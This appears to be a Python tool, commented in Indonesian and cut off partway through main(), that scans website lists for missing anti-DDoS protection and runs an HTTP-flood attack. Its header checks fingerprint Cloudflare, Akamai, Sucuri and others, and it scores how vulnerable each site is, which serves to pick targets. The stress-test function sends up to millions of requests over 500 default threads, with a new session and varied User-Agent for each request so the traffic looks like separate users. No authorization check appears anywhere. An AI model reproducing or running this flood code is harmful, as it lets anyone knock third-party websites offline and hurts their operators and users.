#!/usr/bin/env python3
"""
DDoS Layer 7 Vulnerability Scanner
Tool untuk mengidentifikasi kerentanan DDoS layer 7 dan mendeteksi proteksi anti-DDoS
"""

import requests
import time
import json
import argparse
import sys
from urllib.parse import urlparse
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Dict, List, Optional
import socket
import ssl

class DDoSScanner:
    def __init__(self, timeout: int = 10, max_workers: int = 5):
        self.timeout = timeout
        self.max_workers = max_workers
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
    def check_headers(self, response: requests.Response) -> Dict[str, any]:
        """Memeriksa header response untuk indikasi proteksi anti-DDoS"""
        headers = response.headers
        protection_indicators = {
            'cloudflare': False,
            'aws_shield': False,
            'akamai': False,
            'incapsula': False,
            'sucuri': False,
            'rate_limiting': False,
            'waf_detected': False,
            'cdn_detected': False
        }
        
        # Deteksi Cloudflare
        if 'cf-ray' in headers or 'cf-cache-status' in headers or 'server' in headers and 'cloudflare' in headers.get('server', '').lower():
            protection_indicators['cloudflare'] = True
            protection_indicators['cdn_detected'] = True
            
        # Deteksi AWS Shield/WAF
        if 'x-amzn-requestid' in headers or 'x-amz-cf-id' in headers:
            protection_indicators['aws_shield'] = True
            protection_indicators['waf_detected'] = True
            
        # Deteksi Akamai
        if 'x-akamai-request-id' in headers or 'server' in headers and 'akamai' in headers.get('server', '').lower():
            protection_indicators['akamai'] = True
            protection_indicators['cdn_detected'] = True
            
        # Deteksi Incapsula
        if 'x-iinfo' in headers or 'incap_ses' in headers:
            protection_indicators['incapsula'] = True
            protection_indicators['waf_detected'] = True
            
        # Deteksi Sucuri
        if 'x-sucuri-id' in headers or 'x-sucuri-cache' in headers:
            protection_indicators['sucuri'] = True
            protection_indicators['waf_detected'] = True
            
        # Deteksi Rate Limiting
        rate_limit_headers = ['x-ratelimit-limit', 'x-ratelimit-remaining', 'x-ratelimit-reset', 
                             'retry-after', 'x-rate-limit-limit']
        if any(header in headers for header in rate_limit_headers):
            protection_indicators['rate_limiting'] = True
            
        # Deteksi WAF umum
        waf_headers = ['x-waf', 'x-protected-by', 'x-blocked-by']
        if any(header in headers for header in waf_headers):
            protection_indicators['waf_detected'] = True
            
        return protection_indicators
    
    def test_rate_limiting(self, url: str) -> Dict[str, any]:
        """Menguji apakah server memiliki rate limiting"""
        results = {
            'has_rate_limiting': False,
            'response_times': [],
            'status_codes': [],
            'blocked_requests': 0
        }
        
        try:
            # Mengirim 10 request cepat untuk menguji rate limiting
            for i in range(10):
                start_time = time.time()
                response = self.session.get(url, timeout=self.timeout, allow_redirects=True)
                elapsed = time.time() - start_time
                
                results['response_times'].append(elapsed)
                results['status_codes'].append(response.status_code)
                
                # Deteksi blocking
                if response.status_code in [429, 503, 403]:
                    results['blocked_requests'] += 1
                    results['has_rate_limiting'] = True
                    
                # Delay kecil antara request
                time.sleep(0.1)
                
        except Exception as e:
            pass
            
        return results
    
    def check_ssl_info(self, domain: str) -> Dict[str, any]:
        """Memeriksa informasi SSL/TLS"""
        ssl_info = {
            'has_ssl': False,
            'ssl_version': None,
            'cert_valid': False
        }
        
        try:
            context = ssl.create_default_context()
            with socket.create_connection((domain, 443), timeout=self.timeout) as sock:
                with context.wrap_socket(sock, server_hostname=domain) as ssock:
                    ssl_info['has_ssl'] = True
                    ssl_info['ssl_version'] = ssock.version
                    ssl_info['cert_valid'] = True
        except:
            pass
            
        return ssl_info
    
    def check_timeout_handling(self, url: str) -> Dict[str, any]:
        """Memeriksa bagaimana server menangani timeout"""
        results = {
            'timeout_handling': 'unknown',
            'connection_timeout': None
        }
        
        try:
            # Request dengan timeout sangat pendek
            start_time = time.time()
            response = self.session.get(url, timeout=1, allow_redirects=True)
            elapsed = time.time() - start_time
            results['connection_timeout'] = elapsed
            
            if elapsed < 0.5:
                results['timeout_handling'] = 'fast'
            elif elapsed < 2:
                results['timeout_handling'] = 'normal'
            else:
                results['timeout_handling'] = 'slow'
                
        except requests.exceptions.Timeout:
            results['timeout_handling'] = 'strict'
        except:
            pass
            
        return results
    
    def test_http_flood_vulnerability(self, url: str) -> Dict[str, any]:
        """Menguji kerentanan terhadap serangan HTTP-flood"""
        print(f"[*] Menguji kerentanan HTTP-flood...")
        
        results = {
            'vulnerable_to_http_flood': False,
            'http_flood_score': 0,
            'baseline_response_time': None,
            'under_load_response_time': None,
            'response_time_degradation': 0,
            'successful_requests': 0,
            'failed_requests': 0,
            'blocked_requests': 0,
            'rate_limiting_effective': False,
            'concurrent_handling': 'unknown',
            'methods_tested': []
        }
        
        try:
            # Baseline: Request normal untuk mendapatkan response time dasar
            baseline_times = []
            baseline_successful = 0
            for i in range(5):
                try:
                    start_time = time.time()
                    response = self.session.get(url, timeout=self.timeout, allow_redirects=True)
                    elapsed = time.time() - start_time
                    baseline_times.append(elapsed)
                    if response.status_code == 200:
                        baseline_successful += 1
                except:
                    pass
                time.sleep(0.2)
            
            if baseline_times:
                results['baseline_response_time'] = sum(baseline_times) / len(baseline_times)
            
            # Reset counters untuk flood test
            results['successful_requests'] = 0
            results['failed_requests'] = 0
            results['blocked_requests'] = 0
            
            # Test HTTP-flood: Mengirim banyak concurrent requests
            num_requests = 50  # Jumlah request untuk simulasi flood
            concurrent_workers = 20  # Concurrent connections
            
            def send_request(request_id):
                """Helper function untuk mengirim request"""
                try:
                    start_time = time.time()
                    response = self.session.get(url, timeout=self.timeout, allow_redirects=True)
                    elapsed = time.time() - start_time
                    
                    return {
                        'id': request_id,
                        'status_code': response.status_code,
                        'response_time': elapsed,
                        'success': True
                    }
                except requests.exceptions.Timeout:
                    return {
                        'id': request_id,
                        'status_code': None,
                        'response_time': None,
                        'success': False,
                        'error': 'timeout'
                    }
                except Exception as e:
                    return {
                        'id': request_id,
                        'status_code': None,
                        'response_time': None,
                        'success': False,
                        'error': str(e)
                    }
            
            # Simulasi HTTP-flood dengan concurrent requests
            flood_start_time = time.time()
            flood_response_times = []
            
            with ThreadPoolExecutor(max_workers=concurrent_workers) as executor:
                futures = [executor.submit(send_request, i) for i in range(num_requests)]
                
                for future in as_completed(futures):
                    req_result = future.result()
                    
                    if req_result['success']:
                        results['successful_requests'] += 1
                        if req_result['response_time']:
                            flood_response_times.append(req_result['response_time'])
                        
                        # Deteksi blocking
                        if req_result['status_code'] in [429, 503, 403]:
                            results['blocked_requests'] += 1
                    else:
                        results['failed_requests'] += 1
            
            flood_elapsed = time.time() - flood_start_time
            
            # Analisis hasil
            if flood_response_times:
                results['under_load_response_time'] = sum(flood_response_times) / len(flood_response_times)
                
                if results['baseline_response_time']:
                    degradation = ((results['under_load_response_time'] - results['baseline_response_time']) 
                                  / results['baseline_response_time']) * 100
                    results['response_time_degradation'] = degradation
                    
                    # Jika response time meningkat signifikan, server rentan
                    if degradation > 200:  # Response time lebih dari 3x baseline
                        results['vulnerable_to_http_flood'] = True
                        results['http_flood_score'] += 40
                    elif degradation > 100:  # Response time lebih dari 2x baseline
                        results['http_flood_score'] += 25
                    elif degradation > 50:  # Response time lebih dari 1.5x baseline
                        results['http_flood_score'] += 15
            
            # Evaluasi rate limiting
            if results['blocked_requests'] > num_requests * 0.3:  # >30% blocked
                results['rate_limiting_effective'] = True
                results['http_flood_score'] -= 30
            elif results['blocked_requests'] > 0:
                results['rate_limiting_effective'] = True
                results['http_flood_score'] -= 15
            else:
                results['http_flood_score'] += 30  # Tidak ada rate limiting
            
            # Evaluasi failed requests (server mungkin overload)
            failure_rate = results['failed_requests'] / num_requests * 100
            if failure_rate > 30:  # >30% failed
                results['vulnerable_to_http_flood'] = True
                results['http_flood_score'] += 30
            elif failure_rate > 15:  # >15% failed
                results['http_flood_score'] += 15
            
            # Test berbagai HTTP methods
            methods_to_test = ['GET', 'POST', 'HEAD']
            for method in methods_to_test:
                try:
                    if method == 'GET':
                        response = self.session.get(url, timeout=5, allow_redirects=True)
                    elif method == 'POST':
                        response = self.session.post(url, timeout=5, allow_redirects=True, data={})
                    elif method == 'HEAD':
                        response = self.session.head(url, timeout=5, allow_redirects=True)
                    
                    results['methods_tested'].append({
                        'method': method,
                        'status_code': response.status_code,
                        'allowed': response.status_code not in [405, 501]
                    })
                except:
                    results['methods_tested'].append({
                        'method': method,
                        'status_code': None,
                        'allowed': False
                    })
            
            # Normalisasi score (0-100)
            results['http_flood_score'] = max(0, min(100, results['http_flood_score']))
            
            # Tentukan tingkat kerentanan
            if results['http_flood_score'] >= 60:
                results['vulnerable_to_http_flood'] = True
                results['concurrent_handling'] = 'poor'
            elif results['http_flood_score'] >= 40:
                results['concurrent_handling'] = 'moderate'
            else:
                results['concurrent_handling'] = 'good'
                
        except Exception as e:
            results['error'] = str(e)
            
        return results
    
    def stress_test(self, url: str, num_requests: int = 50, num_threads: int = 500) -> Dict[str, any]:
        """Stress test menggunakan metode HTTP-Flood (Layer 7) untuk menguji ketahanan website dengan beban tinggi"""
        print(f"[*] Memulai HTTP-Flood stress test dengan {num_requests} request dan {num_threads} threads...")
        print(f"[!] PERINGATAN: Stress test ini akan mengirim banyak HTTP request (HTTP-Flood) ke server!")
        
        results = {
            'stress_test_completed': False,
            'total_requests': num_requests,
            'total_threads': num_threads,
            'successful_requests': 0,
            'failed_requests': 0,
            'blocked_requests': 0,
            'timeout_requests': 0,
            'connection_errors': 0,
            'response_times': [],
            'status_codes': {},
            'start_time': None,
            'end_time': None,
            'duration': 0,
            'requests_per_second': 0,
            'server_resilience': 'unknown',
            'server_status': 'unknown',
            'average_response_time': 0,
            'min_response_time': 0,
            'max_response_time': 0,
            'error_details': []
        }
        
        try:
            results['start_time'] = time.time()
            
            # Buat session baru untuk setiap thread (lebih realistis)
            def send_stress_request(request_id):
                """Helper function untuk mengirim request dalam stress test"""
                try:
                    # Buat session baru untuk setiap request (simulasi user berbeda)
                    session = requests.Session()
                    session.headers.update({
                        'User-Agent': f'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (Request-{request_id})',
                        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                        'Accept-Language': 'en-US,en;q=0.5',
                        'Accept-Encoding': 'gzip, deflate',
                        'Connection': 'keep-alive',
                        'Upgrade-Insecure-Requests': '1'
                    })
                    
                    # HTTP-Flood: Mengirim HTTP GET request (Layer 7)
                    start_time = time.time()
                    response = session.get(url, timeout=self.timeout, allow_redirects=True)
                    elapsed = time.time() - start_time
                    
                    return {
                        'id': request_id,
                        'status_code': response.status_code,
                        'response_time': elapsed,
                        'success': True,
                        'error': None
                    }
                except requests.exceptions.Timeout:
                    return {
                        'id': request_id,
                        'status_code': None,
                        'response_time': None,
                        'success': False,
                        'error': 'timeout'
                    }
                except requests.exceptions.ConnectionError:
                    return {
                        'id': request_id,
                        'status_code': None,
                        'response_time': None,
                        'success': False,
                        'error': 'connection_error'
                    }
                except Exception as e:
                    return {
                        'id': request_id,
                        'status_code': None,
                        'response_time': None,
                        'success': False,
                        'error': str(e)
                    }
            
            # Jalankan HTTP-Flood stress test dengan banyak concurrent threads (Layer 7)
            print(f"[*] Mengirim {num_requests} HTTP request dengan {num_threads} concurrent threads (HTTP-Flood)...")
            
            # Peringatan jika jumlah request sangat besar
            if num_requests > 1000000:
                print(f"[!] PERINGATAN: Jumlah request sangat besar ({num_requests:,})!")
                print(f"[!] Proses ini mungkin memakan waktu sangat lama...")
                print(f"[*] Memulai pengiriman request...\n")
            
            completed = 0
            last_progress_time = time.time()
            
            with ThreadPoolExecutor(max_workers=num_threads) as executor:
                # Untuk jumlah request yang sangat besar, gunakan batch processing
                if num_requests > 100000:
                    print(f"[*] Menggunakan batch processing untuk jumlah request besar...")
                    print(f"[*] Mengirim request secara bertahap...\n")
                    
                    batch_size = min(10000, num_requests)  # Batch size maksimal 10k
                    total_batches = (num_requests + batch_size - 1) // batch_size
                    
                    print(f"[*] Total batch: {total_batches:,} (masing-masing {batch_size:,} request)")
                    print(f"[*] Memulai batch pertama...\n")
                    
                    for batch_num in range(total_batches):
                        start_idx = batch_num * batch_size
                        end_idx = min(start_idx + batch_size, num_requests)
                        batch_requests = end_idx - start_idx
                        
                        if batch_num == 0:
                            print(f"[*] Batch {batch_num + 1}/{total_batches}: Mengirim request {start_idx + 1} sampai {end_idx}...")
                            print(f"[*] Menunggu response dari server...\n")
                        elif batch_num % 100 == 0:
                            print(f"[*] Batch {batch_num + 1}/{total_batches}: Mengirim request {start_idx + 1} sampai {end_idx}...")
                        
                        futures = [executor.submit(send_stress_request, i) for i in range(start_idx, end_idx)]
                        
                        for future in as_completed(futures):
                            completed += 1
                            req_result = future.result()
                            request_id = req_result.get('id', completed)
                            
                            if req_result['success']:
                                results['successful_requests'] += 1
                                if req_result['response_time']:
                                    results['response_times'].append(req_result['response_time'])
                                
                                status_code = req_result['status_code']
                                if status_code:
                                    results['status_codes'][status_code] = results['status_codes'].get(status_code, 0) + 1
                                    
                                    # Output real-time untuk setiap request yang berhasil
                                    if status_code == 200:
                                        status_text = "200ok"
                                    else:
                                        status_text = str(status_code)
                                    print(f"berhasil mengirim request {request_id + 1}, respon server= {status_text}", flush=True)
                                    
                                    # Deteksi blocking
                                    if status_code in [429, 503, 403, 502, 504]:
                                        results['blocked_requests'] += 1
                            else:
                                results['failed_requests'] += 1
                                error_type = req_result.get('error', 'unknown')
                                
                                # Output untuk request yang gagal
                                if error_type == 'timeout':
                                    results['timeout_requests'] += 1
                                    print(f"gagal mengirim request {request_id + 1}, error= timeout", flush=True)
                                elif error_type == 'connection_error':
                                    results['connection_errors'] += 1
                                    print(f"gagal mengirim request {request_id + 1}, error= connection error", flush=True)
                                else:
                                    print(f"gagal mengirim request {request_id + 1}, error= {error_type}", flush=True)
                                
                                if error_type not in [e['type'] for e in results['error_details']]:
                                    results['error_details'].append({
                                        'type': error_type,
                                        'count': 1
                                    })
                                else:
                                    for err in results['error_details']:
                                        if err['type'] == error_type:
                                            err['count'] += 1
                            
                            # Progress indicator
                            current_time = time.time()
                            if completed % 100 == 0 or (current_time - last_progress_time) >= 5:
                                print(f"[*] Progress: {completed:,}/{num_requests:,} requests completed ({completed/num_requests*100:.2f}%)...")
                                last_progress_time = current_time
                else:
                    # Untuk jumlah request kecil, gunakan metode normal
                    print(f"[*] Memulai pengiriman request...\n")
                    futures = [executor.submit(send_stress_request, i) for i in range(num_requests)]
                    
                    for future in as_completed(futures):
                        completed += 1
                        req_result = future.result()
                        request_id = req_result.get('id', completed)
                        
                        if req_result['success']:
                            results['successful_requests'] += 1
                            if req_result['response_time']:
                                results['response_times'].append(req_result['response_time'])
                            
                            status_code = req_result['status_code']
                            if status_code:
                                results['status_codes'][status_code] = results['status_codes'].get(status_code, 0) + 1
                                
                                # Output real-time untuk setiap request yang berhasil
                                if status_code == 200:
                                    status_text = "200ok"
                                else:
                                    status_text = str(status_code)
                                print(f"berhasil mengirim request {request_id + 1}, respon server= {status_text}", flush=True)
                                
                                # Deteksi blocking
                                if status_code in [429, 503, 403, 502, 504]:
                                    results['blocked_requests'] += 1
                        else:
                            results['failed_requests'] += 1
                            error_type = req_result.get('error', 'unknown')
                            
                            # Output untuk request yang gagal
                            if error_type == 'timeout':
                                results['timeout_requests'] += 1
                                print(f"gagal mengirim request {request_id + 1}, error= timeout", flush=True)
                            elif error_type == 'connection_error':
                                results['connection_errors'] += 1
                                print(f"gagal mengirim request {request_id + 1}, error= connection error", flush=True)
                            else:
                                print(f"gagal mengirim request {request_id + 1}, error= {error_type}", flush=True)
                            
                            if error_type not in [e['type'] for e in results['error_details']]:
                                results['error_details'].append({
                                    'type': error_type,
                                    'count': 1
                                })
                            else:
                                for err in results['error_details']:
                                    if err['type'] == error_type:
                                        err['count'] += 1
                        
                        # Progress indicator
                        current_time = time.time()
                        if completed % 100 == 0 or (current_time - last_progress_time) >= 5:
                            print(f"[*] Progress: {completed:,}/{num_requests:,} requests completed ({completed/num_requests*100:.2f}%)...")
                            last_progress_time = current_time
            
            results['end_time'] = time.time()
            results['duration'] = results['end_time'] - results['start_time']
            
            # Hitung requests per second
            if results['duration'] > 0:
                results['requests_per_second'] = num_requests / results['duration']
            
            # Analisis response times
            if results['response_times']:
                results['average_response_time'] = sum(results['response_times']) / len(results['response_times'])
                results['min_response_time'] = min(results['response_times'])
                results['max_response_time'] = max(results['response_times'])
            
            # Evaluasi ketahanan server
            success_rate = (results['successful_requests'] / num_requests) * 100
            failure_rate = (results['failed_requests'] / num_requests) * 100
            block_rate = (results['blocked_requests'] / num_requests) * 100
            
            # Tentukan status server
            if failure_rate > 50 or results['connection_errors'] > num_requests * 0.3:
                results['server_status'] = 'down_or_overloaded'
                results['server_resilience'] = 'very_poor'
            elif failure_rate > 30:
                results['server_status'] = 'degraded'
                results['server_resilience'] = 'poor'
            elif failure_rate > 15:
                results['server_status'] = 'struggling'
                results['server_resilience'] = 'moderate'
            elif block_rate > 30:
                results['server_status'] = 'protected'
                results['server_resilience'] = 'good'  # Server memblokir dengan baik
            elif success_rate > 80:
                results['server_status'] = 'stable'
                results['server_resilience'] = 'excellent'
            else:
                results['server_status'] = 'stable'
                results['server_resilience'] = 'good'
            
            results['stress_test_completed'] = True
            
            print(f"[+] Stress test selesai dalam {results['duration']:.2f} detik")
            print(f"[+] Success rate: {success_rate:.1f}%")
            print(f"[+] Failure rate: {failure_rate:.1f}%")
            
        except Exception as e:
            results['error'] = str(e)
            results['stress_test_completed'] = False
            print(f"[!] Error selama stress test: {e}")
            
        return results
    
    def scan_website(self, url: str) -> Dict[str, any]:
        """Melakukan scanning lengkap pada sebuah website"""
        # Normalisasi URL
        if not url.startswith(('http://', 'https://')):
            url = 'https://' + url
            
        parsed = urlparse(url)
        domain = parsed.netloc or parsed.path.split('/')[0]
        
        result = {
            'url': url,
            'domain': domain,
            'status': 'unknown',
            'vulnerable': False,
            'has_protection': False,
            'protection_details': {},
            'vulnerability_score': 0,
            'recommendations': []
        }
        
        try:
            # Request awal untuk mendapatkan response
            print(f"[*] Scanning {url}...")
            response = self.session.get(url, timeout=self.timeout, allow_redirects=True)
            
            result['status'] = 'online'
            result['status_code'] = response.status_code
            result['server'] = response.headers.get('Server', 'Unknown')
            
            # Periksa header untuk proteksi
            protection_indicators = self.check_headers(response)
            result['protection_details'] = protection_indicators
            
            # Deteksi proteksi
            has_protection = any([
                protection_indicators['cloudflare'],
                protection_indicators['aws_shield'],
                protection_indicators['akamai'],
                protection_indicators['incapsula'],
                protection_indicators['sucuri'],
                protection_indicators['rate_limiting'],
                protection_indicators['waf_detected']
            ])
            
            result['has_protection'] = has_protection
            
            # Test rate limiting
            rate_limit_test = self.test_rate_limiting(url)
            if rate_limit_test['has_rate_limiting']:
                result['protection_details']['rate_limiting'] = True
                result['has_protection'] = True
                
            # Periksa SSL
            ssl_info = self.check_ssl_info(domain)
            result['ssl_info'] = ssl_info
            
            # Periksa timeout handling
            timeout_info = self.check_timeout_handling(url)
            result['timeout_handling'] = timeout_info
            
            # Test HTTP-flood vulnerability
            http_flood_test = self.test_http_flood_vulnerability(url)
            result['http_flood_test'] = http_flood_test
            
            # Hitung vulnerability score (0-100, semakin tinggi semakin rentan)
            score = 0
            
            if not has_protection:
                score += 40
                
            if not protection_indicators['rate_limiting'] and not rate_limit_test['has_rate_limiting']:
                score += 30
                
            if not protection_indicators['waf_detected']:
                score += 20
                
            if not protection_indicators['cdn_detected']:
                score += 10
                
            if timeout_info['timeout_handling'] == 'slow':
                score += 10
            
            # Tambahkan HTTP-flood score ke total vulnerability score
            if http_flood_test.get('vulnerable_to_http_flood', False):
                score += 30  # Bonus score jika rentan HTTP-flood
            elif http_flood_test.get('http_flood_score', 0) > 50:
                score += 20
            elif http_flood_test.get('http_flood_score', 0) > 30:
                score += 10
                
            result['vulnerability_score'] = min(100, score)  # Cap di 100
            result['vulnerable'] = score >= 50
            
            # Tambahkan flag khusus untuk HTTP-flood
            result['vulnerable_to_http_flood'] = http_flood_test.get('vulnerable_to_http_flood', False)
            
            # Generate recommendations
            if not has_protection:
                result['recommendations'].append("Website tidak memiliki proteksi anti-DDoS yang terdeteksi")
                
            if not protection_indicators['rate_limiting'] and not rate_limit_test['has_rate_limiting']:
                result['recommendations'].append("Implementasikan rate limiting untuk mencegah serangan DDoS")
                
            if not protection_indicators['waf_detected']:
                result['recommendations'].append("Pertimbangkan menggunakan WAF (Web Application Firewall)")
                
            if not protection_indicators['cdn_detected']:
                result['recommendations'].append("Gunakan CDN dengan proteksi DDoS seperti Cloudflare")
                
            if not ssl_info['has_ssl']:
                result['recommendations'].append("Implementasikan SSL/TLS untuk keamanan tambahan")
            
            # Rekomendasi khusus untuk HTTP-flood
            if http_flood_test.get('vulnerable_to_http_flood', False):
                result['recommendations'].append("⚠️ RENTAN terhadap serangan HTTP-flood! Implementasikan proteksi segera")
                
            if http_flood_test.get('http_flood_score', 0) > 50:
                result['recommendations'].append("Server menunjukkan degradasi performa signifikan saat menerima banyak request")
                
            if not http_flood_test.get('rate_limiting_effective', False):
                result['recommendations'].append("Rate limiting tidak efektif dalam mencegah HTTP-flood")
                
            if http_flood_test.get('concurrent_handling') == 'poor':
                result['recommendations'].append("Kemampuan server menangani concurrent requests sangat rendah")
                
        except requests.exceptions.SSLError:
            result['status'] = 'ssl_error'
            result['vulnerability_score'] = 30
        except requests.exceptions.Timeout:
            result['status'] = 'timeout'
            result['vulnerability_score'] = 20
        except requests.exceptions.ConnectionError:
            result['status'] = 'connection_error'
        except Exception as e:
            result['status'] = 'error'
            result['error'] = str(e)
            
        return result
    
    def scan_list(self, file_path: str, output_file: Optional[str] = None) -> List[Dict[str, any]]:
        """Memindai list website dari file"""
        results = []
        
        try:
            with open(file_path, 'r', encoding='utf-8') as f:
                urls = [line.strip() for line in f if line.strip() and not line.startswith('#')]
        except FileNotFoundError:
            print(f"[!] File {file_path} tidak ditemukan!")
            return results
        except Exception as e:
            print(f"[!] Error membaca file: {e}")
            return results
            
        print(f"[*] Memulai scanning {len(urls)} website...\n")
        
        # Scan dengan thread pool untuk mempercepat
        with ThreadPoolExecutor(max_workers=self.max_workers) as executor:
            future_to_url = {executor.submit(self.scan_website, url): url for url in urls}
            
            for future in as_completed(future_to_url):
                result = future.result()
                results.append(result)
                
                # Print hasil real-time
                self.print_result(result)
                print()
        
        # Simpan hasil ke file jika diminta
        if output_file:
            self.save_results(results, output_file)
            
        return results
    
    def print_result(self, result: Dict[str, any]):
        """Mencetak hasil scanning"""
        print(f"{'='*60}")
        print(f"URL: {result['url']}")
        print(f"Domain: {result['domain']}")
        print(f"Status: {result['status']}")
        
        if result['status'] == 'online':
            print(f"Status Code: {result.get('status_code', 'N/A')}")
            print(f"Server: {result.get('server', 'Unknown')}")
            print(f"\nProteksi Anti-DDoS: {'✓ ADA' if result['has_protection'] else '✗ TIDAK ADA'}")
            
            if result['protection_details']:
                print("\nDetail Proteksi:")
                for key, value in result['protection_details'].items():
                    if value:
                        print(f"  - {key.replace('_', ' ').title()}: ✓")
            
            # Tampilkan hasil HTTP-flood test
            if 'http_flood_test' in result:
                http_flood = result['http_flood_test']
                print(f"\n{'='*60}")
                print("HASIL TEST HTTP-FLOOD:")
                print(f"{'='*60}")
                print(f"Rentan terhadap HTTP-Flood: {'⚠️ YA - RENTAN!' if http_flood.get('vulnerable_to_http_flood', False) else '✓ TIDAK'}")
                print(f"HTTP-Flood Score: {http_flood.get('http_flood_score', 0)}/100")
                print(f"Kemampuan Concurrent Handling: {http_flood.get('concurrent_handling', 'unknown').upper()}")
                
                if http_flood.get('baseline_response_time'):
                    print(f"\nResponse Time Baseline: {http_flood['baseline_response_time']:.3f}s")
                if http_flood.get('under_load_response_time'):
                    print(f"Response Time Under Load: {http_flood['under_load_response_time']:.3f}s")
                if http_flood.get('response_time_degradation'):
                    print(f"Degradasi Response Time: {http_flood['response_time_degradation']:.1f}%")
                
                print(f"\nStatistik Request:")
                print(f"  - Successful: {http_flood.get('successful_requests', 0)}")
                print(f"  - Failed: {http_flood.get('failed_requests', 0)}")
                print(f"  - Blocked: {http_flood.get('blocked_requests', 0)}")
                print(f"  - Rate Limiting Efektif: {'✓ YA' if http_flood.get('rate_limiting_effective', False) else '✗ TIDAK'}")
                
                if http_flood.get('methods_tested'):
                    print(f"\nHTTP Methods Tested:")
                    for method_info in http_flood['methods_tested']:
                        status = "✓ Allowed" if method_info.get('allowed') else "✗ Blocked"
                        print(f"  - {method_info.get('method', 'N/A')}: {status} (Status: {method_info.get('status_code', 'N/A')})")
                        
            print(f"\n{'='*60}")
            print(f"Vulnerability Score: {result['vulnerability_score']}/100")
            print(f"Rentan terhadap DDoS: {'✓ YA' if result['vulnerable'] else '✗ TIDAK'}")
            if result.get('vulnerable_to_http_flood', False):
                print(f"⚠️ RENTAN terhadap HTTP-Flood Attack!")
            
            if result['recommendations']:
                print("\nRekomendasi:")
                for i, rec in enumerate(result['recommendations'], 1):
                    print(f"  {i}. {rec}")
        else:
            print(f"Error: {result.get('error', 'Unknown error')}")
    
    def print_stress_result(self, result: Dict[str, any]):
        """Mencetak hasil stress test HTTP-Flood"""
        print(f"\n{'='*60}")
        print("HASIL STRESS TEST (HTTP-FLOOD - LAYER 7)")
        print(f"{'='*60}")
        print(f"URL: {result.get('url', 'N/A')}")
        print(f"Metode: HTTP-Flood (Layer 7 DDoS)")
        print(f"\nKonfigurasi Test:")
        print(f"  - Total Requests: {result.get('total_requests', 0)}")
        print(f"  - Concurrent Threads: {result.get('total_threads', 0)}")
        print(f"  - Duration: {result.get('duration', 0):.2f} detik")
        print(f"  - Requests/Second: {result.get('requests_per_second', 0):.2f}")
        
        print(f"\nStatistik Request:")
        print(f"  - Successful: {result.get('successful_requests', 0)} ({result.get('successful_requests', 0)/result.get('total_requests', 1)*100:.1f}%)")
        print(f"  - Failed: {result.get('failed_requests', 0)} ({result.get('failed_requests', 0)/result.get('total_requests', 1)*100:.1f}%)")
        print(f"  - Blocked: {result.get('blocked_requests', 0)} ({result.get('blocked_requests', 0)/result.get('total_requests', 1)*100:.1f}%)")
        print(f"  - Timeout: {result.get('timeout_requests', 0)}")
        print(f"  - Connection Errors: {result.get('connection_errors', 0)}")
        
        if result.get('response_times'):
            print(f"\nResponse Time Statistics:")
            print(f"  - Average: {result.get('average_response_time', 0):.3f}s")
            print(f"  - Minimum: {result.get('min_response_time', 0):.3f}s")
            print(f"  - Maximum: {result.get('max_response_time', 0):.3f}s")
        
        if result.get('status_codes'):
            print(f"\nStatus Codes Distribution:")
            for status_code, count in sorted(result['status_codes'].items()):
                percentage = (count / result.get('total_requests', 1)) * 100
                print(f"  - {status_code}: {count} ({percentage:.1f}%)")
        
        if result.get('error_details'):
            print(f"\nError Details:")
            for err in result['error_details']:
                print(f"  - {err['type']}: {err['count']} occurrences")
        
        print(f"\nEvaluasi Ketahanan Server:")
        resilience = result.get('server_resilience', 'unknown')
        status = result.get('server_status', 'unknown')
        
        resilience_map = {
            'excellent': '✓ SANGAT TANGGUH',
            'good': '✓ TANGGUH',
            'moderate': '⚠ MODERAT',
            'poor': '✗ LEMAH',
            'very_poor': '✗ SANGAT LEMAH'
        }
        
        status_map = {
            'stable': '✓ STABIL',
            'protected': '✓ TERPROTEKSI',
            'struggling': '⚠ BERJUANG',
            'degraded': '✗ TERDEGRADASI',
            'down_or_overloaded': '✗ DOWN/OVERLOAD'
        }
        
        print(f"  - Server Resilience: {resilience_map.get(resilience, resilience.upper())}")
        print(f"  - Server Status: {status_map.get(status, status.upper())}")
        
        # Kesimpulan
        print(f"\n{'='*60}")
        if resilience in ['excellent', 'good']:
            print("✓ KESIMPULAN: Server menunjukkan ketahanan yang baik terhadap stress test")
        elif resilience == 'moderate':
            print("⚠ KESIMPULAN: Server menunjukkan ketahanan sedang, pertimbangkan optimasi")
        else:
            print("✗ KESIMPULAN: Server rentan terhadap beban tinggi, perlu perbaikan segera")
        print(f"{'='*60}")
    
    def save_results(self, results: List[Dict[str, any]], output_file: str):
        """Menyimpan hasil ke file JSON"""
        try:
            with open(output_file, 'w', encoding='utf-8') as f:
                json.dump(results, f, indent=2, ensure_ascii=False)
            print(f"\n[+] Hasil disimpan ke {output_file}")
        except Exception as e:
            print(f"[!] Error menyimpan hasil: {e}")


def main():
    parser = argparse.ArgumentParser(
        description='DDoS Layer 7 Vulnerability Scanner',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Contoh penggunaan:
  python scan.py -u https://example.com
  python scan.py -l websites.txt
  python scan.py -l websites.txt -o results.json
  python scan.py -u https://example.com -s
  python scan.py -u https://example.com -s -r 100 -th 1000
        """
    )
    
    parser.add_argument('-u', '--url', help='URL website yang akan di-scan')
    parser.add_argument('-l', '--list', help='File berisi list URL (satu per baris)')
    parser.add_argument('-o', '--output', help='File output untuk menyimpan hasil (JSON)')
    parser.add_argument('-t', '--timeout', type=int, default=10, help='Timeout untuk setiap request (default: 10)')
    parser.add_argument('-w', '--workers', type=int, default=5, help='Jumlah worker thread untuk batch scan (default: 5)')
    parser.add_argument('-s', '--stress', action='store_true', help='Jalankan stress test HTTP-Flood (menguji ketahanan server dengan Layer 7)')
    parser.add_argument('-r', '--requests', type=int, default=50, help='Jumlah request untuk stress test HTTP-Flood (default: 50)')
    parser.add_argument('-th', '--threads', type=int, default=500, help='Jumlah concurrent threads untuk stress test HTTP-Flood (default: 500)')
    
    args = parser.parse_args()
    
    if not args.url and not args.list:
        parser.print_help()
        sys.exit(1)
    
    scanner = DDoSScanner(timeout=args.timeout, max_workers=args.workers)
    
    if args.stress:
        # Stress test mode
        if not args.url:
            print("[!] Error: Stress test memerlukan URL (-u)")
            sys.exit(1)
        
        # Normalisasi URL
        url = args.url
